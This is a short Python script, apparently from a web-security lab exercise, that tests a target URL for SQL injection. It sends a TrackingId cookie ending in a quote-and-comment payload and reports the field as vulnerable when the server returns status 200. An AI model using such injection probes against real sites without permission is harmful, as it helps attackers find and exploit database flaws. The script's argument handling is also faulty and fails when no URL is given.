import requests, sys, urllib3


if __name__ == "__main__":
    try:
        url = sys.argv[1]
    except IndexError:
        print()

    cookies = {"TrackingId": "ZrQfbWRg3K1rwVFT'--", "session":"WMDOlhyawvHho8iRv9yXG1wQdosVa2xL"}

    resp = requests.get(url, cookies=cookies)

    if resp.status_code == 200:
        print("[+]TrackingId vulneravel a sqlinjection")